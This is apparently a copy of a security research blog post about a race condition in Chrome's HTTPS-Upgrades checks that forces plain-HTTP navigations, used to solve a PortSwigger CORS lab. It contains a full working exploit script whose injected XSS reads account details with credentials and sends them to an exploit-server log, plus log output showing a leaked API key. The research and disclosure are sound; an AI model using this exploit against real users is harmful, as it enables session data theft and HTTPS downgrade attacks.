# racing-past-https-first

- **Source URL:** https://portswigger.net/research/racing-past-https-first
- **Fetched:** 2026-12-10
- **Researcher:** garethheyes
- **Method:** curl + trafilatura readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---

- **Published:** Tuesday, 8 December 2026 at 14:28 UTC
- **Updated:** Tuesday, 8 December 2026 at 14:28 UTC

How a mismatch between two checks in Chrome's HTTPS-Upgrades code lets a page force a plain-HTTP top-level navigation, and why that brings a PortSwigger lab back to life.

Since Chrome 154, "Always Use Secure Connections" is on by default. Chrome upgrades every http:// navigation to https://. If that fails, it shows an "ask before HTTP" warning instead of quietly falling back. That breaks the official solution to our 
[CORS vulnerability with trusted insecure protocols](https://portswigger.net/web-security/cors/lab-breaking-https-attack)
 lab, which needs the victim to load an [XSS](/web-security/cross-site-scripting) on an 
HTTP-only
 subdomain.

So we needed a way to create a race condition that would allow us to load a http URL and solve the lab. I looked at the Chrome source code and found the back/forward cache could be useful.

Here's the relevant part of HttpsUpgradesInterceptor::MaybeCreateLoaderOnHstsQueryCompleted:

```
// If this is a back/forward navigation to a failed upgrade, then don't
// intercept to upgrade the navigation.
auto* entry = web_contents->GetController().GetPendingEntry();
if (entry && entry->GetTransitionType() & 
ui::PAGE_TRANSITION_FORWARD_BACK &&
    tab_helper->has_failed_upgrade(url)) {
  RecordNavigationRequestSecurityLevel(
      NavigationRequestSecurityLevel::kInsecure);
  std::move(callback).Run({});   // <-- load over HTTP, no upgrade
  return;
}
```
And here's the check in HttpsUpgradesNavigationThrottle::WillStartRequest that's meant to show the warning in that case:

```
if ((handle->GetPageTransition() & ui::PAGE_TRANSITION_FORWARD_BACK &&
     tab_helper->has_failed_upgrade(handle->GetURL())) &&
    !handle->GetURL().SchemeIsCryptographic()) {
  if (IsInterstitialEnabled(interstitial_state_)) {
    ... // show the "ask before HTTP" warning
```
The two conditions don't test the same thing:

- Interceptor: "Is the controller's pending entry back/forward?" There's one pending entry per tab, shared by every frame in it.
- Throttle: "Is this navigation back/forward?"

The url checked against has\_failed\_upgrade is the URL being requested, not the pending entry's URL.

So the bypass needs:

1\. A tab where http://stock.LAB/?…XSS… has already failed an upgrade. That just takes one blocked navigation to it.

2\. A back/forward pending entry belonging to some other frame in that tab, e.g. an iframe doing history.back().

3\. An ordinary (link/script) main-frame navigation to the same http://stock.LAB/?…XSS... URL that reaches the interceptor while (2) is still pending.

In that state the interceptor skips the upgrade. The throttle sees a non-back/forward navigation and lets it through. Since there was no upgrade, there's no fallback redirect, so WillRedirectRequest never shows the warning either. The navigation loads over plain HTTP.

The race window is wide. The interceptor's check runs after an async HSTS lookup (a Mojo round trip). The iframe's back navigation stays pending for a full network round trip to the exploit server (\~70 ms from the victim). In practice the very first attempt won.

The exploit works as follows:

- window.open(xss) opens a popup to the stock XSS. Chrome blocks it, but records that this URL failed to upgrade in the popup's tab.
- After three seconds, the exploit page navigates the popup back to /exploit?race, so your script runs in that tab again.
- The popup loads an iframe and, once the page has loaded, navigates the iframe to a second URL. This gives the iframe a history entry to go back to.
- The popup then navigates itself to the XSS URL and immediately calls `history.back()` in the iframe. Chrome sees a pending back navigation for a URL that already failed, skips the HTTPS upgrade, and loads the stock page over HTTP.
- The XSS makes a credentialed request to /accountDetails. Because http://stock.YOUR-LAB-ID.web-security-academy.net is a trusted origin, it can read the response and send it to your exploit server's log.

```
<script>
var xss = "http://stock.YOUR-LAB-ID.web-security-academy.net/?productId=4<script>
var req = new XMLHttpRequest();
req.onload = reqListener;
req.open('get','https://YOUR-LAB-ID.web-security-academy.net/accountDetails',true);
 req.withCredentials = true;
req.send();
function reqListener() {location='https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/log?key='%2bthis.responseText; };%3c/script>&storeId=1";
    if (window == top && location.search == '?race') {
        var f = document.createElement('iframe');
        f.src = '/exploit?a';
        document.documentElement.appendChild(f);
        onload = function() {
            setTimeout(function() {
                f.onload = function() {
                    f.onload = null;
                    location = xss;
                    f.contentWindow.history.back();
                };
                f.contentWindow.location = '/exploit?b';
            }, 50);
        };
    } else if (window == top) {
        var w = window.open(xss);
        setTimeout(function() { w.location = '/exploit?race'; }, 3000);
    }
    </script>
```
15:47:07 /exploit?race HTTP/1.1" 200

15:47:07 /exploit?a HTTP/1.1" 200

15:47:08 /exploit?b HTTP/1.1"

15:47:08 /log?key={"username": "administrator", "email": "", "apikey": "B4rXOf4e2z438ef5fE3sd5TTrY1fgJTI",...}

Submitting the key returned {"correct":true}\` and solved the lab!

This bypass isn't specific to the lab. Any page that can open (or already controls) a top-level browsing context can make Chrome load an arbitrary http:// URL on port 80 without the HTTPS upgrade and without the "ask before HTTP" warning. The only setup is one blocked navigation to that URL in the same tab. That reopens the downgrade attacks HTTPS-First is meant to prevent: a network attacker can tamper with the HTTP response, and an HTTP-only origin regains a top-level context.

The fix is straightforward. The interceptor should check the navigation's own transition type, just as the throttle does, instead of `GetController().GetPendingEntry()`. A pending entry is shared by every frame in the tab and can belong to a different navigation.
